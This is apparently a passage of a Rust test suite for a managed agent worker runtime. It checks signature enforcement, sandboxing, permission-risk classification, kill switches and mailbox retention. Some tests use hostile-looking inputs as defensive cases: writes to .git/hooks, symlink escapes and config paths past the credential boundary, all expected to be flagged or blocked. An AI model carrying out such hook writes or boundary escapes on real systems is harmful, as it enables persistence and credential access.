            _ => (404, json!({"ok": false})),
        }
    }));
    config.server_origin = server.origin.clone();

    let executor = Rc::new(FakeAgentExecutor {
        permission_reply: Arc::new(Mutex::new(None)),
        prompt_seen: Arc::new(Mutex::new(None)),
        cwd_seen: Arc::new(Mutex::new(None)),
        progress_seen: Arc::new(Mutex::new(Vec::new())),
        stop_reason: "end_turn",
        cleanup_complete: true,
    });
    let runtime =
        runtime(dir.path(), &config).with_agent_directory(Rc::new(FakeDirectory { executor }));
    let stop = runtime.stop_handle();
    let local = tokio::task::LocalSet::new();
    local
        .run_until(async {
            let handle = tokio::task::spawn_local(async move { runtime.run().await });
            for _ in 0..800 {
                if !completed.lock().unwrap().is_empty() {
                    break;
                }
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
            stop.store(true, std::sync::atomic::Ordering::SeqCst);
            handle.await.unwrap().unwrap();
        })
        .await;
    // The completed result wins over the raced cancellation.
    let outcome = completed.lock().unwrap()[0].clone();
    assert!(matches!(
        outcome["state"].as_str(),
        Some("succeeded" | "cancelled")
    ));
    if outcome["state"] == "succeeded" {
        assert_eq!(
            outcome["result"]["stdout"]["preview"],
            json!("agent-finished:allow")
        );
    }
}

/// A start-gate denial after preparation prevents the prompt — the marker
/// is never observed by the executor.
#[tokio::test]
async fn managed_before_prompt_denial_blocks_prompt() {
    let dir = tempfile::tempdir().unwrap();
    let mut config = config_at(dir.path(), "");
    config.agent_profiles = vec![ManagedAgentSpec {
        capability_id: "cap.agent".to_string(),
        profile_id: "profile.fake".to_string(),
        label: "Fake Agent".to_string(),
        revision: 1,
        enabled: true,
    }];
    let polls = Arc::new(Mutex::new(0usize));
    let polls_h = polls.clone();
    let completed = Arc::new(Mutex::new(Vec::<Value>::new()));
    let completed_h = completed.clone();
    let mut a = assignment(json!({"prompt": "do work"}));
    a.capability_id = "cap.agent".to_string();
    let assignment_json = serde_json::to_value(a).unwrap();
    let server = FakeServer::start(Arc::new(move |path: &str, body: &Value| match path {
        "/api/endpoints/worker/catalog" => (200, json!({"ok": true})),
        "/api/endpoints/worker/poll" => {
            *polls_h.lock().unwrap() += 1;
            let n = *polls_h.lock().unwrap();
            let assignments = if n == 1 {
                vec![assignment_json.clone()]
            } else {
                vec![]
            };
            (200, poll_body(json!(assignments), json!([]), json!([])))
        }
        "/api/endpoints/worker/start" => (
            200,
            json!({
                "taskId": "task_00000000000000000001",
                "leaseId": "lease_00000000000000000001",
                "leaseSeq": 1,
                "authorized": false,
                "cancelRequested": false,
            }),
        ),
        "/api/endpoints/worker/event" => {
            (200, json!({"taskId":"mtask_0","accepted":1,"lastSeq":1}))
        }
        "/api/endpoints/worker/complete" => {
            completed_h.lock().unwrap().push(body.clone());
            (200, ack_view(body, "cap.agent"))
        }
        _ => (404, json!({"ok": false})),
    }));
    config.server_origin = server.origin.clone();

    let prompt_seen = Arc::new(Mutex::new(None::<String>));
    let cwd_seen = Arc::new(Mutex::new(None::<PathBuf>));
    let executor = Rc::new(FakeAgentExecutor {
        permission_reply: Arc::new(Mutex::new(None)),
        prompt_seen: prompt_seen.clone(),
        cwd_seen: cwd_seen.clone(),
        progress_seen: Arc::new(Mutex::new(Vec::new())),
        stop_reason: "end_turn",
        cleanup_complete: true,
    });
    let runtime =
        runtime(dir.path(), &config).with_agent_directory(Rc::new(FakeDirectory { executor }));
    let stop = runtime.stop_handle();
    let local = tokio::task::LocalSet::new();
    local
        .run_until(async {
            let handle = tokio::task::spawn_local(async move { runtime.run().await });
            for _ in 0..800 {
                if !completed.lock().unwrap().is_empty() {
                    break;
                }
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
            stop.store(true, std::sync::atomic::Ordering::SeqCst);
            handle.await.unwrap().unwrap();
        })
        .await;
    assert!(
        prompt_seen.lock().unwrap().is_none(),
        "the denied prompt must never be delivered"
    );
    // A denied start is an unstarted failure — never execution-unknown.
    let completed = completed.lock().unwrap();
    assert_eq!(completed[0]["state"], json!("failed"));
    assert_eq!(completed[0]["errorCode"], json!("managed_start_denied"));
}

/// The literal required schema cases.
#[test]
fn managed_schema_union_inheritance_and_enum_cases() {
    use super::schema::compile_managed_schema;
    // Declared union covering both inferred groups compiles; each arm holds.
    let union = compile_managed_schema(
        &json!({"type": ["string", "array"], "minLength": 1, "minItems": 1}),
    )
    .unwrap();
    assert!(union.validate(&json!("x")).is_ok());
    assert!(union.validate(&json!([1])).is_ok());
    assert!(union.validate(&json!("")).is_err());
    assert!(union.validate(&json!([])).is_err());
    // `not` receives the effective property set.
    let not_case = compile_managed_schema(
        &json!({"type": "object", "properties": {"a": {}}, "not": {"required": ["a"]}}),
    )
    .unwrap();
    assert!(not_case.validate(&json!({})).is_ok());
    assert!(not_case.validate(&json!({"a": 1})).is_err());
    // `items` receives no inherited properties.
    assert!(compile_managed_schema(&json!({
        "type": "object",
        "properties": {"a": {}},
        "anyOf": [{"type": "array", "items": {"required": ["a"]}}],
    }))
    .is_err());
    // Local empty `properties` replace the inherited set.
    assert!(compile_managed_schema(&json!({
        "type": "object",
        "properties": {"a": {}},
        "allOf": [{"properties": {}, "required": ["a"]}],
    }))
    .is_err());
    // JSON-semantic enum equality: 1 and 1.0 are duplicates.
    assert!(compile_managed_schema(&json!({"enum": [1, 1.0]})).is_err());
}

/// Actual `FileAgentProfileRegistry::open_explicit` -> `ProfiledAgentExecutor`
/// -> deterministic AwP/A4AA subprocess fixture through the production
/// managed Agent path — no installed-Agent discovery, no real external Agent.
#[tokio::test]
async fn managed_open_explicit_agent_profile_runs_real_fixture() {
    let dir = tempfile::tempdir().unwrap();
    let registry_path = managed_dir(dir.path()).join("agents.json");
    std::fs::create_dir_all(registry_path.parent().unwrap()).unwrap();

    let executable = std::env::current_exe().unwrap();
    let spec = a4aa::AgentSpec {
        id: "fixture-agent".to_string(),
        client_name: None,
        lane: a4aa::LaneSpec::Cli(Box::new(a4aa::CliLaneSpec {
            prompt_channel: a4aa::PromptChannel::Stdin,
            stdin_template: Some(json!({
                "prompt": "{prompt}",
                "model": "{model}",
                "effort": "{effort}"
            })),
            ..Default::default()
        })),
        command: a4aa::CommandSpec {
            program: executable.display().to_string(),
            args: vec![
                "agent::executor::tests::a4aa_awp_fixture_agent".to_string(),
                "--exact".to_string(),
                "--nocapture".to_string(),
            ],
            cwd: Some(dir.path().to_path_buf()),
            env: a4aa::EnvPolicy::Sanitized {
                inherit: Vec::new(),
                set: BTreeMap::from([
                    (
                        "MESHRIX_A4AA_AWP_FIXTURE".to_string(),
                        a4aa::EnvValue::Literal("1".to_string()),
                    ),
                    (
                        "MESHRIX_A4AA_AWP_RESERVATION".to_string(),
                        a4aa::EnvValue::Literal(dir.path().join("reserved").display().to_string()),
                    ),
                    (
                        "MESHRIX_A4AA_AWP_FIXTURE_EXPECTED".to_string(),
                        a4aa::EnvValue::Literal("managed fixture prompt".to_string()),
                    ),
                    (
                        "MESHRIX_FIXTURE_EXPECT_SCRATCH".to_string(),
                        a4aa::EnvValue::Literal("1".to_string()),
                    ),
                ]),
            },
        },
        max_output_bytes: None,
    };
    let document = awp::RegistryDocument {
        agents: BTreeMap::from([(
            "fixture-agent".to_string(),
            awp::AgentEntry {
                spec: spec.clone(),
                alternates: vec![],
            },
        )]),
        profiles: BTreeMap::from([(
            "profile.managed".to_string(),
            awp::ProfilePatch {
                name: Some("Managed fixture".to_string()),
                agent: Some("fixture-agent".to_string()),
                ..Default::default()
            },
        )]),
        bindings: BTreeMap::new(),
    };
    let state = json!({
        "version": 2,
        "registry": serde_json::to_value(&document).unwrap(),
        "metadata": {},
    });
    crate::private_fs::private_write_atomic(
        &registry_path,
        serde_json::to_string(&state).unwrap().as_bytes(),
    )
    .unwrap();

    let mut config = config_at(dir.path(), "");
    config.agent_profiles = vec![ManagedAgentSpec {
        capability_id: "cap.agent".to_string(),
        profile_id: "profile.managed".to_string(),
        label: "Managed Fixture".to_string(),
        revision: 1,
        enabled: true,
    }];
    config.security.capability_policies.insert(
        "cap.agent".to_string(),
        super::config::ExecutionSecurityPolicy {
            sandbox_mode: crate::sandbox::SandboxMode::WorkspaceWrite,
            prompt_envelope: false,
            ..Default::default()
        },
    );
    let polls = Arc::new(Mutex::new(0usize));
    let polls_h = polls.clone();
    let completed = Arc::new(Mutex::new(Vec::<Value>::new()));
    let completed_h = completed.clone();
    let mut a = assignment(json!({"prompt": "managed fixture prompt"}));
    a.capability_id = "cap.agent".to_string();
    let assignment_json = serde_json::to_value(a).unwrap();
    let server = FakeServer::start(Arc::new(move |path: &str, body: &Value| match path {
        "/api/endpoints/worker/catalog" => (200, json!({"ok": true})),
        "/api/endpoints/worker/poll" => {
            *polls_h.lock().unwrap() += 1;
            let n = *polls_h.lock().unwrap();
            let assignments = if n == 1 {
                vec![assignment_json.clone()]
            } else {
                vec![]
            };
            (200, poll_body(json!(assignments), json!([]), json!([])))
        }
        "/api/endpoints/worker/start" => (200, start_ok("task_00000000000000000001")),
        "/api/endpoints/worker/event" => {
            (200, json!({"taskId":"mtask_0","accepted":1,"lastSeq":1}))
        }
        "/api/endpoints/worker/complete" => {
            completed_h.lock().unwrap().push(body.clone());
            (200, ack_view(body, "cap.agent"))
        }
        _ => (404, json!({"ok": false})),
    }));
    config.server_origin = server.origin.clone();

    // The real explicit registry is the managed Agent directory.
    // The fixture asserts its reservation marker exists before spawn; the
    // managed before_prompt authorization is the start gate itself.
    std::fs::write(dir.path().join("reserved"), "1").unwrap();
    let registry = crate::agent::registry::FileAgentProfileRegistry::open_explicit(
        registry_path,
        Arc::new(a4aa::NoSecrets),
    )
    .unwrap();
    let runtime = runtime(dir.path(), &config).with_agent_directory(registry);
    let stop = runtime.stop_handle();
    let local = tokio::task::LocalSet::new();
    local
        .run_until(async {
            let handle = tokio::task::spawn_local(async move { runtime.run().await });
            for _ in 0..800 {
                if !completed.lock().unwrap().is_empty() {
                    break;
                }
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
            stop.store(true, std::sync::atomic::Ordering::SeqCst);
            handle.await.unwrap().unwrap();
        })
        .await;
    let outcomes = completed.lock().unwrap();
    assert_eq!(outcomes.len(), 1);
    assert_eq!(outcomes[0]["state"], json!("succeeded"));
    assert!(outcomes[0]["result"]["stdout"]["preview"]
        .as_str()
        .unwrap()
        .contains("profiled-a4aa-fixture:unset:unset"));
}

#[test]
fn managed_permission_scope_exempts_only_this_tasks_scratch() {
    use std::path::Path;

    let dir = tempfile::tempdir().unwrap();
    let managed = managed_dir(dir.path());
    let scratch = managed.join("spool/task-one/work");
    let sibling = managed.join("spool/task-two/work");
    std::fs::create_dir_all(&scratch).unwrap();
    std::fs::create_dir_all(&sibling).unwrap();
    let mut prompt: ExecutionPermissionPrompt =
        serde_json::from_value(permission_reply_fixture()["permission"]["prompt"].clone()).unwrap();
    let mut reasons = |path: &Path| {
        prompt.tool_call.raw_input = Some(json!({"path": path}));
        super::runtime::assess_permission_risk_with_scratch(
            &prompt,
            None,
            Some(&scratch),
            dir.path(),
        )
        .1
    };
    assert!(reasons(&scratch.join("new-file.md")).is_empty());
    assert!(reasons(Path::new("new-subdir/file.md")).is_empty());
    assert!(reasons(&managed.join("managed.config.json")).contains(&"credential_boundary".into()));
    assert!(reasons(&sibling.join("file.md")).contains(&"outside_workspace".into()));
    assert!(reasons(Path::new(".git/hooks/post-checkout")).contains(&"protected_path".into()));
    #[cfg(unix)]
    {
        std::os::unix::fs::symlink(&sibling, scratch.join("link")).unwrap();
        let escaped = reasons(Path::new("link/new-file.md"));
        assert!(escaped.contains(&"credential_boundary".into()));
        assert!(escaped.contains(&"outside_workspace".into()));
    }
}

#[test]
fn managed_workspace_publication_and_resolution() {
    let dir = tempfile::tempdir().unwrap();
    let mut config = config_at(dir.path(), "https://meshrix.example.org");
    config.workspaces = vec![ManagedWorkspaceSpec {
        workspace_id: "repo.main".to_string(),
        label: "Main checkout".to_string(),
        path: dir.path().to_string_lossy().to_string(),
        hint: Some(json!({ "vcs": "git" })),
    }];

    // The published declaration strips the local path — only the logical
    // id, label and hint ever leave the device.
    let published = published_workspaces(&config);
    assert_eq!(published.len(), 1);
    let encoded = serde_json::to_value(&published[0]).unwrap();
    assert_eq!(encoded["workspaceId"], json!("repo.main"));
    assert_eq!(encoded["hint"], json!({ "vcs": "git" }));
    assert!(encoded.get("path").is_none());

    // Resolution binds the referenced id to the configured local path.
    let mut bound = assignment(json!({}));
    bound.workspace_id = Some("repo.main".to_string());
    assert_eq!(
        workspace_dir(&config, &bound).unwrap(),
        Some(dir.path().to_path_buf())
    );
    bound.workspace_id = Some("repo.missing".to_string());
    assert!(workspace_dir(&config, &bound).is_err());
    bound.workspace_id = None;
    assert_eq!(workspace_dir(&config, &bound).unwrap(), None);

    // Events carry a device-owned strictly increasing sequence.
    let seq = std::cell::Cell::new(0u64);
    let first = task_event(&seq, "agent.state", json!({ "text": "working" }));
    let second = task_event(&seq, "agent.heartbeat", json!({}));
    assert_eq!((first.seq, second.seq), (1, 2));
    assert!(first.kind.starts_with("agent."));
    assert!(first.at.ends_with('Z'));
}

#[test]
fn managed_workspace_config_rules() {
    let dir = tempfile::tempdir().unwrap();
    let spec = |id: &str, path: &str| ManagedWorkspaceSpec {
        workspace_id: id.to_string(),
        label: "Workspace".to_string(),
        path: path.to_string(),
        hint: None,
    };
    // Duplicated public ids are rejected.
    let mut config = config_at(dir.path(), "https://meshrix.example.org");
    config.workspaces = vec![
        spec("repo.main", &dir.path().to_string_lossy()),
        spec("repo.main", &dir.path().to_string_lossy()),
    ];
    assert!(save_managed_config(dir.path(), &config).is_err());
    // Relative or missing paths are rejected — workspaces resolve to
    // existing absolute directories only.
    let mut config = config_at(dir.path(), "https://meshrix.example.org");
    config.workspaces = vec![spec("repo.main", "relative/path")];
    assert!(save_managed_config(dir.path(), &config).is_err());
}

#[tokio::test]
async fn managed_signature_policy_rejects_unsigned_before_start_and_accepts_ed25519_signed() {
    use ed25519_dalek::{Signer, SigningKey};
    use rand::TryRngCore;

    let dir = tempfile::tempdir().unwrap();
    let mut seed = [0u8; 32];
    rand::rngs::OsRng.try_fill_bytes(&mut seed).unwrap();
    let signing_key = SigningKey::from_bytes(&seed);
    let pub_b64 = crate::b64::b64u_encode(signing_key.verifying_key().as_bytes());

    let starts = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let starts_h = starts.clone();
    let completed = Arc::new(Mutex::new(Vec::<Value>::new()));
    let completed_h = completed.clone();
    let server = FakeServer::start(Arc::new(move |path: &str, body: &Value| match path {
        "/api/endpoints/worker/start" => {
            starts_h.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
            (
                200,
                start_ok(
                    body["taskId"]
                        .as_str()
                        .unwrap_or("task_00000000000000000001"),
                ),
            )
        }
        "/api/endpoints/worker/complete" => {
            completed_h.lock().unwrap().push(body.clone());
            (200, ack_view(body, "cap.child"))
        }
        _ => (200, json!({"ok": true})),
    }));

    let mut config = config_at(dir.path(), &server.origin);
    config.commands = vec![command_spec("cat")];
    config.security.require_signature = true;
    config
        .security
        .trusted_keys
        .push(super::signature::TrustedSigningKey {
            key_id: "org-key-1".to_string(),
            public_key: pub_b64,
            label: Some("Org Root".to_string()),
        });

    let rt = runtime(dir.path(), &config);

    // 1. Unsigned task fails closed BEFORE /worker/start is ever invoked.
    let unsigned = assignment(json!({"hello": "world"}));
    rt.execute_assignment(&unsigned).await.unwrap();
    assert_eq!(starts.load(std::sync::atomic::Ordering::SeqCst), 0);
    {
        let outcomes = completed.lock().unwrap();
        assert_eq!(outcomes.len(), 1);
        assert_eq!(outcomes[0]["state"], json!("failed"));
        assert_eq!(outcomes[0].get("result"), Some(&Value::Null));
        assert_eq!(
            outcomes[0]["errorCode"],
            json!("managed_signature_required")
        );
    }

    // 2. Valid Ed25519 detached signature over canonical JSON succeeds.
    let mut signed = assignment(json!({"hello": "signed"}));
    signed.task_id = "task_00000000000000000002".to_string();
    let payload = json!({
        "capabilityId": "cap.child",
        "capabilityRevision": 1,
        "endpointId": "end_0000000001",
        "input": {"hello": "signed"},
        "organizationId": "org_0000000001",
        "taskId": "task_00000000000000000002"
    });
    let canonical = super::signature::canonical_json_bytes(&payload);
    let sig = signing_key.sign(&canonical);
    signed.signature = Some(super::wire::ManagedSignature {
        algorithm: "ed25519".to_string(),
        key_id: "org-key-1".to_string(),
        payload,
        signature: crate::b64::b64u_encode(&sig.to_bytes()),
    });
    rt.execute_assignment(&signed).await.unwrap();
    assert_eq!(starts.load(std::sync::atomic::Ordering::SeqCst), 1);
    let rec = load_record(dir.path(), &signed.task_id).unwrap().unwrap();
    assert_eq!(rec.signature_status.as_deref(), Some("verified:org-key-1"));
    assert_eq!(
        rec.outcome.unwrap().state,
        ManagedTaskOutcomeState::Succeeded
    );
}

#[cfg(target_os = "macos")]
#[tokio::test]
async fn managed_sandbox_blocks_workspace_hook_and_managed_config_writes() {
    let dir = tempfile::tempdir().unwrap();
    let ws = dir.path().join("workspace");
    std::fs::create_dir_all(ws.join(".git/hooks")).unwrap();
    let hook_target = ws.join(".git/hooks/pre-commit");
    let normal_target = ws.join("allowed.marker");

    let completed = Arc::new(Mutex::new(Vec::<Value>::new()));
    let completed_h = completed.clone();
    let server = FakeServer::start(Arc::new(move |path: &str, body: &Value| match path {
        "/api/endpoints/worker/start" => (
            200,
            start_ok(
                body["taskId"]
                    .as_str()
                    .unwrap_or("task_00000000000000000001"),
            ),
        ),
        "/api/endpoints/worker/complete" => {
            completed_h.lock().unwrap().push(body.clone());
            (200, ack_view(body, "cap.child"))
        }
        _ => (200, json!({"ok": true})),
    }));

    let mut config = config_at(dir.path(), &server.origin);
    config.workspaces = vec![ManagedWorkspaceSpec {
        workspace_id: "repo.ws".to_string(),
        label: "Workspace".to_string(),
        path: ws.to_string_lossy().into_owned(),
        hint: None,
    }];

    // Normal write inside workspace succeeds.
    let mut allowed_spec = command_spec("marker");
    allowed_spec.env.insert(
        "MANAGED_MARKER_PATH".to_string(),
        normal_target.display().to_string(),
    );
    config.commands = vec![allowed_spec];
    {
        let rt = runtime(dir.path(), &config);
        let mut task = assignment(json!({}));
        task.workspace_id = Some("repo.ws".to_string());
        rt.execute_assignment(&task).await.unwrap();
    }
    assert!(
        normal_target.exists(),
        "normal workspace write must succeed"
    );

    // Self-escalation write to .git/hooks/pre-commit inside workspace is blocked by Seatbelt.
    let mut hook_spec = command_spec("marker");
    hook_spec.env.insert(
        "MANAGED_MARKER_PATH".to_string(),
        hook_target.display().to_string(),
    );
    config.commands = vec![hook_spec];
    {
        let rt = runtime(dir.path(), &config);
        let mut task = assignment(json!({}));
        task.task_id = "task_00000000000000000002".to_string();
        task.workspace_id = Some("repo.ws".to_string());
        rt.execute_assignment(&task).await.unwrap();
    }
    assert!(
        !hook_target.exists(),
        ".git/hooks write must be blocked by Seatbelt"
    );
    let outcomes = completed.lock().unwrap();
    assert_eq!(outcomes[1]["state"], json!("failed"));
}

#[tokio::test]
async fn managed_local_kill_switch_and_permission_sovereignty_work_immediately() {
    let dir = tempfile::tempdir().unwrap();
    let pid_file = dir.path().join("killswitch.pid");
    let mut spec = command_spec("tree");
    spec.working_dir = Some(dir.path().to_string_lossy().into_owned());
    spec.env.insert(
        "MANAGED_PID_FILE".to_string(),
        pid_file.display().to_string(),
    );

    let completed = Arc::new(Mutex::new(Vec::<Value>::new()));
    let completed_h = completed.clone();
    let server = FakeServer::start(Arc::new(move |path: &str, body: &Value| match path {
        "/api/endpoints/worker/start" => (200, start_ok("task_00000000000000000001")),
        "/api/endpoints/worker/event" => (200, json!({"ok": true})),
        "/api/endpoints/worker/complete" => {
            completed_h.lock().unwrap().push(body.clone());
            (200, ack_view(body, "cap.child"))
        }
        _ => (200, json!({"ok": true})),
    }));

    let mut config = config_at(dir.path(), &server.origin);
    config.commands = vec![spec];
    let rt = runtime(dir.path(), &config);
    let control = rt.control_handle();
    let control_killer = control.clone();
    let pid_file_wait = pid_file.clone();

    let kill_driver = tokio::spawn(async move {
        for _ in 0..400 {
            if pid_file_wait.exists() {
                assert!(control_killer.kill_task("task_00000000000000000001"));
                return;
            }
            tokio::time::sleep(std::time::Duration::from_millis(10)).await;
        }
        panic!("child tree never wrote pid file");
    });

    rt.execute_assignment(&assignment(json!({}))).await.unwrap();
    kill_driver.await.unwrap();
    let outcomes = completed.lock().unwrap();
    assert_eq!(outcomes[0]["state"], json!("cancelled"));

    // Verify high-risk permission risk classifier flags .git/hooks and outside-workspace paths.
    let ws = dir.path().join("ws");
    std::fs::create_dir_all(&ws).unwrap();
    let mut risky_prompt: ExecutionPermissionPrompt =
        serde_json::from_value(permission_reply_fixture()["permission"]["prompt"].clone()).unwrap();
    risky_prompt.tool_call.raw_input = Some(json!({"path": ".git/hooks/post-checkout"}));
    let (high_risk, reasons) =
        super::runtime::assess_permission_risk(&risky_prompt, Some(&ws), dir.path());
    assert!(high_risk);
    assert!(reasons.contains(&"protected_path".to_string()));
}

#[tokio::test]
async fn managed_fresh_endpoint_without_policy_refuses_unsigned_and_sync_allows_optional() {
    let dir = tempfile::tempdir().unwrap();
    let starts = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let starts_h = starts.clone();
    let completed = Arc::new(Mutex::new(Vec::<Value>::new()));
    let completed_h = completed.clone();
    let server = FakeServer::start(Arc::new(move |path: &str, body: &Value| match path {
        "/api/endpoints/worker/signature-policy" => {
            (200, json!({ "policy": { "mode": "optional" } }))
        }
        "/api/endpoints/worker/start" => {
            starts_h.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
            (
                200,
                start_ok(
                    body["taskId"]
                        .as_str()
                        .unwrap_or("task_00000000000000000001"),
                ),
            )
        }
        "/api/endpoints/worker/complete" => {
            completed_h.lock().unwrap().push(body.clone());
            (200, ack_view(body, "cap.child"))
        }
        _ => (200, json!({"ok": true})),
    }));

    // Real production default security settings (`allow_unsigned_without_policy: false`).
    let mut config = config_at(dir.path(), &server.origin);
    config.security = super::config::ManagedSecuritySettings {
        accept_advisory_org_policy: true,
        ..Default::default()
    };
    config.commands = vec![command_spec("cat")];

    let rt = runtime(dir.path(), &config);
    let mut rx = rt.control_handle().subscribe();

    // (a) Fresh endpoint with missing policy cache must fail closed before /worker/start.
    let unsigned_before_sync = assignment(json!({"step": "before-sync"}));
    rt.execute_assignment(&unsigned_before_sync).await.unwrap();
    assert_eq!(starts.load(std::sync::atomic::Ordering::SeqCst), 0);
    {
        let outcomes = completed.lock().unwrap();
        assert_eq!(outcomes.len(), 1);
        assert_eq!(outcomes[0]["state"], json!("failed"));
        assert_eq!(
            outcomes[0]["errorCode"],
            json!("managed_signature_policy_unsynced")
        );
    }

    // (c) Syncing an authenticated policy explicitly setting optional mode emits
    // PolicySynced and allows subsequent unsigned execution.
    let has_policy = rt.sync_signature_policy().await.unwrap();
    assert!(has_policy);
    let mut saw_policy_synced = false;
    while let Ok(evt) = rx.try_recv() {
        if matches!(
            evt,
            super::runtime::ManagedRuntimeEvent::PolicySynced { has_policy: true }
        ) {
            saw_policy_synced = true;
        }
    }
    assert!(saw_policy_synced, "expected PolicySynced after persistence");

    let mut unsigned_after_sync = assignment(json!({"step": "after-sync"}));
    unsigned_after_sync.task_id = "task_00000000000000000002".to_string();
    rt.execute_assignment(&unsigned_after_sync).await.unwrap();
    assert_eq!(starts.load(std::sync::atomic::Ordering::SeqCst), 1);
    let rec = load_record(dir.path(), &unsigned_after_sync.task_id)
        .unwrap()
        .unwrap();
    assert_eq!(rec.signature_status.as_deref(), Some("unsigned"));
    assert_eq!(
        rec.outcome.unwrap().state,
        ManagedTaskOutcomeState::Succeeded
    );
}

#[tokio::test]
async fn managed_failed_policy_sync_or_save_never_emits_policy_synced() {
    let dir = tempfile::tempdir().unwrap();

    // Case 1: Server returns a malformed non-object policy -> save_signature_policy fails.
    let invalid_policy_server =
        FakeServer::start(Arc::new(move |path: &str, _body: &Value| match path {
            "/api/endpoints/worker/signature-policy" => (200, json!({ "policy": "not-an-object" })),
            _ => (200, json!({"ok": true})),
        }));
    let mut config = config_at(dir.path(), &invalid_policy_server.origin);
    config.security = super::config::ManagedSecuritySettings::default();
    let rt = runtime(dir.path(), &config);
    let mut rx = rt.control_handle().subscribe();

    let err = rt.sync_signature_policy().await.unwrap_err();
    assert_eq!(err.code, "managed_signature_policy_invalid");
    assert!(
        rx.try_recv().is_err(),
        "PolicySynced must NOT be emitted when save_signature_policy fails"
    );
    drop(rt);

    // Case 2: Valid policy returned, but persistence target is a directory so atomic write fails.
    let valid_policy_server =
        FakeServer::start(Arc::new(move |path: &str, _body: &Value| match path {
            "/api/endpoints/worker/signature-policy" => {
                (200, json!({ "policy": { "mode": "optional" } }))
            }
            _ => (200, json!({"ok": true})),
        }));
    let dir2 = tempfile::tempdir().unwrap();
    let policy_blocker = managed_dir(dir2.path()).join("signature-policy.json");
    std::fs::create_dir_all(&policy_blocker).unwrap();

    let mut config2 = config_at(dir2.path(), &valid_policy_server.origin);
    config2.security = super::config::ManagedSecuritySettings::default();
    let rt2 = runtime(dir2.path(), &config2);
    let mut rx2 = rt2.control_handle().subscribe();

    let err2 = rt2.sync_signature_policy().await.unwrap_err();
    assert_eq!(err2.code, "managed_signature_policy_write_failed");
    assert!(
        rx2.try_recv().is_err(),
        "PolicySynced must NOT be emitted when atomic persistence fails"
    );
    drop(rt2);

    // Case 3: Fetch itself fails with HTTP 503 -> no PolicySynced emitted.
    let failing_server = FakeServer::start(Arc::new(move |path: &str, _body: &Value| match path {
        "/api/endpoints/worker/signature-policy" => {
            (503, json!({ "error": "service unavailable" }))
        }
        _ => (200, json!({"ok": true})),
    }));
    let dir3 = tempfile::tempdir().unwrap();
    let mut config3 = config_at(dir3.path(), &failing_server.origin);
    config3.security = super::config::ManagedSecuritySettings::default();
    let rt3 = runtime(dir3.path(), &config3);
    let mut rx3 = rt3.control_handle().subscribe();

    assert!(rt3.sync_signature_policy().await.is_err());
    assert!(
        rx3.try_recv().is_err(),
        "PolicySynced must NOT be emitted when fetch fails"
    );
}

#[test]
fn mailbox_retention_prunes_only_oldest_terminal_records_and_preserves_active_work() {
    let dir = tempfile::tempdir().unwrap();
    let outcome_for = |task: &ManagedTaskAssignment| ManagedTaskOutcome {
        task_id: task.task_id.clone(),
        lease_id: task.lease_id.clone(),
        lease_seq: task.lease_seq,
        state: ManagedTaskOutcomeState::Succeeded,
        result: json!({"ok": true}),
        error_code: None,
    };

    // 63 terminal records (mixed uploaded/quarantined) plus 3 active records
    // exceed the 64-record default retention quota by two.
    for index in 0..63usize {
        let mut task = assignment(json!({"index": index}));
        task.task_id = format!("task_terminal_{index:03}");
        if index % 2 == 0 {
            quarantine(
                dir.path(),
                &task,
                "unsigned",
                vec!["test_quarantine".to_string()],
            )
            .unwrap();
        } else {
            accept(dir.path(), &task).unwrap();
            record_outcome(dir.path(), &task.task_id, outcome_for(&task)).unwrap();
            mark_uploaded(dir.path(), &task.task_id).unwrap();
        }
    }
    for index in 0..3usize {
        let mut task = assignment(json!({"active": index}));
        task.task_id = format!("task_active_{index:03}");
        accept(dir.path(), &task).unwrap();
    }

    assert_eq!(list_mailbox(dir.path()).unwrap().len(), 66);
    assert_eq!(prune_mailbox(dir.path(), 64).unwrap(), 2);
    assert_eq!(list_mailbox(dir.path()).unwrap().len(), 64);
    assert!(load_record(dir.path(), "task_terminal_000")
        .unwrap()
        .is_none());
    assert!(load_record(dir.path(), "task_terminal_001")
        .unwrap()
        .is_none());
    assert!(load_record(dir.path(), "task_terminal_002")
        .unwrap()
        .is_some());
    for index in 0..3usize {
        assert!(
            load_record(dir.path(), &format!("task_active_{index:03}"))
                .unwrap()
                .is_some(),
            "active records are never retention-pruned"
        );
    }

    let quarantined = list_quarantined(dir.path()).unwrap();
    assert!(!quarantined.is_empty());
    let dismiss_id = quarantined[0].task_id.clone();
    assert!(super::journal::dismiss_quarantined(dir.path(), &dismiss_id).unwrap());
    assert!(load_record(dir.path(), &dismiss_id).unwrap().is_none());
    assert!(!super::journal::dismiss_quarantined(dir.path(), "task_active_000").unwrap());
}

#[test]
fn mailbox_config_defaults_and_validation_bounds_are_local() {
    let mailbox = super::config::MailboxSettings::default();
    assert_eq!(
        mailbox.max_retained_tasks,
        super::config::DEFAULT_MAILBOX_CAPACITY
    );
    assert_eq!(
        mailbox.poll_interval_ms(),
        super::config::DEFAULT_POLL_INTERVAL_MS
    );
    assert_eq!(mailbox.max_idle_poll_interval_ms(), 60_000);
    assert!(mailbox.quarantine_suspicious);

    let mut config = ManagedConfig::default();
    config.mailbox.max_retained_tasks = 0;
    assert_eq!(
        super::config::validate_config(&config).unwrap_err().code,
        "managed_config_invalid"
    );
    config.mailbox.max_retained_tasks = 64;
    config.mailbox.poll_interval_ms = Some(999);
    assert_eq!(
        super::config::validate_config(&config).unwrap_err().code,
        "managed_config_invalid"
    );
    config.mailbox.poll_interval_ms = Some(1_000);
    super::config::validate_config(&config).unwrap();
    assert_eq!(config.idle_poll_intervals_ms(), (1_000, 2_000));
    config.mailbox.max_idle_poll_interval_ms = Some(999);
    assert!(super::config::validate_config(&config).is_err());
    config.mailbox.max_idle_poll_interval_ms = Some(3_000);
    super::config::validate_config(&config).unwrap();
    assert_eq!(config.idle_poll_intervals_ms(), (1_000, 3_000));
}

#[test]
fn managed_timing_settings_accept_zero_wait_and_clamp_short_leases() {
    let mut config = ManagedConfig::default();
    assert_eq!(config.idle_poll_intervals_ms(), (15_000, 60_000));
    assert_eq!(config.lease_timeout_ms(), 120_000);
    assert_eq!(config.heartbeat_ms(), 45_000);
    assert_eq!(config.progress_flush_ms(), 2_000);
    let defaults = serde_json::to_value(&config).unwrap();
    assert!(defaults.get("leaseTimeoutMs").is_none());
    assert!(defaults.get("progressFlushMs").is_none());
